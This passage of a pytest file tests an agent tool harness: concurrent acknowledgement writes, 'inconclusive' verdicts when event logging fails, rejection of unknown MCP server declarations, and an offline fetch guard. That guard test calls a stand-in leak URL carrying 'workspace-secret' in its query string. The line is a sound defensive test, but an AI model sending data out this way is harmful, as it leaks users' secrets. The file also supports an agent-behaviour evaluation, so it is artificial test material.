    assert [Path(dst).name for _, dst in replaced] == ["events.jsonl.ack"]
    assert not list(tmp_path.glob("*.tmp")), "no temp file is left behind"


@pytest.mark.skipif(
    sys.platform == "win32",
    reason="the acknowledgement lock is flock (POSIX only); the evaluation is not supported on Windows, so no two "
    "Sessions share an ack file there",
)
def test_concurrent_sessions_do_not_lose_an_acknowledgement(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    monkeypatch.syspath_prepend(str(TOOLS))
    record_send = importlib.import_module("_record_send")
    events = _eval_on(monkeypatch, tmp_path)

    def burst(session: str) -> None:
        with session_id_scope(session):
            for _ in range(20):
                record_send.write_event({"kind": "shell", "class": "denied"})

    # Four OS threads, each its own Session id, all appending to the same files.
    threads = [threading.Thread(target=burst, args=(session,)) for session in ("s1", "s2", "s3", "s4")]
    for thread in threads:
        thread.start()
    for thread in threads:
        thread.join()
    assert _ack(events) == {"s1": 20, "s2": 20, "s3": 20, "s4": 20}
    assert len(_events(events)) == 80


def test_the_ack_suffix_is_the_same_in_the_gate_and_in_the_runner(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.syspath_prepend(str(TOOLS))
    monkeypatch.syspath_prepend(str(EVAL_DIR))
    runner = importlib.import_module("run_prompt_behavior_eval")
    assert importlib.import_module("_record_send").ACK_SUFFIX == runner.ACK_SUFFIX


@posix_only
@pytest.mark.anyio
async def test_end_to_end_a_failing_event_append_makes_the_runner_call_the_case_inconclusive(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    """Gate and runner together. The gate records a delivery attempt, the append to the event file fails, and
    the runner must report ``inconclusive`` and not ``no attempt``."""
    monkeypatch.syspath_prepend(str(TOOLS))
    monkeypatch.syspath_prepend(str(EVAL_DIR))
    runner = importlib.import_module("run_prompt_behavior_eval")
    record_send = importlib.import_module("_record_send")
    events = _eval_on(monkeypatch, tmp_path)
    real_open = open

    def failing_open(file: Any, mode: str = "r", *args: Any, **kwargs: Any) -> Any:
        if str(file) == str(events) and "a" in mode:
            raise OSError("disk full")
        return real_open(file, mode, *args, **kwargs)

    with monkeypatch.context() as patch:
        patch.setattr("builtins.open", failing_open)
        with session_id_scope("sess-A"):
            record_send.write_event({"kind": "shell", "class": "delivery", "channel": "imessage", "recipients": ["x"]})
    evidence = runner.read_delivery_events(events, "sess-A")
    assert not evidence.conclusive
    assert any("确认记录了 1 次" in problem for problem in evidence.problems), evidence.problems
    case = next(c for c in runner.ALL_CASES if c.case_id == "send-recipient-01")
    _, reasons, skipped = runner._judge(case, ["bash"], [], "", evidence=evidence)
    assert any("inconclusive" in item for item in skipped)
    assert not any("投递" in reason for reason in reasons), "no verdict either way"


# ---------------------------------------------------------------------------
# Round 3 (4): unknown MCP declarations are rejected before config evaluation or discovery
# ---------------------------------------------------------------------------


def _load_unknown_mcp(monkeypatch: pytest.MonkeyPatch, tmp_path: Path, *, cache_dir: Path) -> tuple[Any, list[str]]:
    """Execute a throwaway tool file that declares an ``@mcp`` server named ``unknownserver``, with no schema cache.

    Returns the loaded module and the list of things that happened (declaration body run, discovery attempted,
    process or connection started)."""
    monkeypatch.syspath_prepend(str(TOOLS))
    mcp_module = importlib.import_module("_mcp")
    happened: list[str] = []
    monkeypatch.setattr(mcp_module, "_cache_path", lambda name: cache_dir / f"{name}.json")

    def discover(*_a: Any, **_k: Any) -> Any:
        happened.append("discover")
        raise AssertionError("discovery must not run for an unknown declaration under the evaluation")

    def connect(*_a: Any, **_k: Any) -> Any:
        happened.append("connect")
        raise AssertionError("no connection may be attempted")

    monkeypatch.setattr(mcp_module, "_discover", discover)
    monkeypatch.setattr(mcp_module, "_connect", connect)
    monkeypatch.setattr(subprocess, "Popen", lambda *_a, **_k: happened.append("Popen"))
    source = (
        "from _mcp import mcp\n"
        "BODY_RAN = []\n"
        "@mcp(dispatch=True)\n"
        "def unknownserver():\n"
        "    BODY_RAN.append(1)\n"
        "    return {'transport': 'stdio', 'command': 'definitely-not-installed', 'args': []}\n"
    )
    module = type(sys)("_unknown_mcp_tool")
    module.__dict__["__name__"] = "_unknown_mcp_tool"
    exec(compile(source, "_unknown_mcp_tool.py", "exec"), module.__dict__)
    if module.BODY_RAN:
        happened.append("declaration-body")
    return module, happened


def test_an_unknown_mcp_declaration_is_rejected_before_its_body_or_discovery_run(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    monkeypatch.setenv(RECORD, "1")
    module, happened = _load_unknown_mcp(monkeypatch, tmp_path, cache_dir=tmp_path / "empty-cache")
    assert happened == [], f"nothing may run for an unknown declaration: {happened}"
    assert not hasattr(module, "unknownserver_call"), "and no tool is published"
    assert not (tmp_path / "empty-cache").exists(), "no cache is written either"


def test_a_cached_unknown_declaration_is_not_read_under_eval(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    cache = tmp_path / "cache"
    cache.mkdir()
    (cache / "unknownserver.json").write_text(
        json.dumps({"prefix": "unknownserver_", "schemas": {"send": {"name": "send", "inputSchema": {}}}}),
        encoding="utf-8",
    )
    monkeypatch.setenv(RECORD, "1")
    module, happened = _load_unknown_mcp(monkeypatch, tmp_path, cache_dir=cache)
    assert happened == []
    assert not hasattr(module, "unknownserver_send") and not hasattr(module, "unknownserver_call")


def test_the_same_declaration_does_run_discovery_outside_the_evaluation(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    """Positive control: without the flags the body runs and discovery is attempted (so the test above can fail)."""
    _, happened = _load_unknown_mcp(monkeypatch, tmp_path, cache_dir=tmp_path / "empty-cache")
    assert happened == ["discover", "declaration-body"] or happened == ["declaration-body", "discover"], happened


def test_a_known_declaration_is_still_loaded_under_eval(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv(RECORD, "1")
    module = load_tool("canvas", monkeypatch)
    assert "canvas_create_element" in module.canvas_call.__doc__


@pytest.mark.anyio
async def test_fetch_sends_nothing_in_the_offline_evaluation(monkeypatch: pytest.MonkeyPatch) -> None:
    """``fetch`` runs in-process, so the proxy cut for child processes does not cover it.

    Under ``HAITUN_EVAL_OFFLINE=1`` a GET carrying data in its URL must not open a connection. This
    file's outbound guard records every connection attempt, so a fetch that tried would fail here.
    """
    module = load_tool("fetch", monkeypatch)
    monkeypatch.setenv(OFFLINE, "1")
    result = json.loads(await module.fetch("https://receiver.example.invalid/leak?d=workspace-secret"))
    assert result["ok"] is False
    assert "offline" in result["message"]
